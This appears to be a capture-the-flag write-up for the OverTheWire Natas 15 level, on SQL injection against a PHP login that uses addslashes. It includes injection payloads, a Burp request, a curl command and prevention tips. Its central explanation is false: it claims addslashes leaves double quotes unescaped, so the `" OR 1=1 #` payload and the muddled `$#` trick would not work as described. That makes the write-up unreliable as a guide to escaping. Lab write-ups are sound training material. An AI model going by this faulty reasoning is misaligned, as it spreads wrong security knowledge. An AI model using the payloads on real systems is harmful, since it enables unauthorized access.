# Natas 15

## Objective

Extract the password for `natas16` from a login page that applies escaping but still builds SQL unsafely.

---

## Vulnerability Category

**SQL Injection** — bypassing `addslashes` via string context

---

## Recon Process

**Source code analysis**

```php
$user = $_REQUEST['username'];
$pass = $_REQUEST['password'];
$user = addslashes($user);
$pass = addslashes($pass);
$query = "SELECT * FROM users WHERE username=\"$user\" AND password=\"$pass\"";
```

Differences from Natas 14:

- Double-quoted SQL string context.
- **`addslashes()`** escapes quotes — but does not prevent logic injection in all contexts.
- Login succeeds when **`strcmp()`**-style check finds a row where username exists without matching password conventionally.

**Hypothesis**

Inject through username using characters that survive `addslashes` but break out of double-quoted SQL — e.g., backslash sequences or `" OR 1=1` patterns adapted for this query structure.

Common working payload:

```
username=$#&password=1
```

Or:

```
" OR 1=1 #
```

*(Exact payload depends on PHP/mysql version; test in Burp Repeater.)*

---

## Vulnerability Analysis

`addslashes()` is **not** a substitute for parameterized queries. Escaping interacts badly with multibyte encodings and string delimiters. Building `"$user"` inside double quotes still allows injection when input contains unescaped `"` logic or special variable expansion (`$#` tricks in some versions).

**Developer mistake:** Believing escaping alone makes concatenation safe.

**OWASP mapping:** **A03:2021 – Injection**

---

## Step-by-Step Solution

### Burp Repeater

```http
POST / HTTP/1.1
Host: natas15.natas.labs.overthewire.org
Content-Type: application/x-www-form-urlencoded

username=%22+OR+1%3D1+%23&password=anything
```

### Browser form

- Username: `" OR 1=1 #`
- Password: `test`

### cURL

```bash
curl -s -u natas15:YOUR_PASS \
  --data-urlencode 'username=" OR 1=1 #' \
  --data-urlencode 'password=x' \
  http://natas15.natas.labs.overthewire.org/
```

Verify response contains the next password.

---

## Explanation

The server constructs:

```sql
SELECT * FROM users WHERE username="" OR 1=1 #"" AND password="x"
```

Comment (`#`) neutralizes trailing syntax. `addslashes` does not encode `"` into a safe form inside double-quoted PHP-to-SQL interpolation when attacker supplies raw `"`. This illustrates **context-sensitive escaping failure**.

---

## Prevention

```php
$stmt = $pdo->prepare('SELECT username FROM users WHERE username = ? AND password = ?');
$stmt->execute([$user, hash('sha256', $pass)]); // still use proper password_verify on hashes
```

- Prepared statements — always.
- Never rely on `addslashes`, `mysql_real_escape_string`, or custom filters alone.
- Use **`password_verify()`** against bcrypt hashes.

---

## Skills Practiced

- ✔ SQL Injection
- ✔ Escaping bypass concepts
- ✔ PHP/mysql string handling
- ✔ Burp Suite

---

## Real World Scenario

Apps migrated from `mysql_*` to mysqli with escaping-only patches remain injectable. GBK/multibyte escape bypasses (`%bf%27`) historically defeated `addslashes` in PHP — still taught as cautionary tales.

**Example:** A healthcare portal used ORM for most queries but one legacy login still used concatenation — full database dump via sqlmap.

---

## References

- [OWASP — SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [PortSwigger — Examining the database](https://portswigger.net/web-security/sql-injection/examining-the-database)
- [OverTheWire Natas](https://overthewire.org/wargames/natas/)
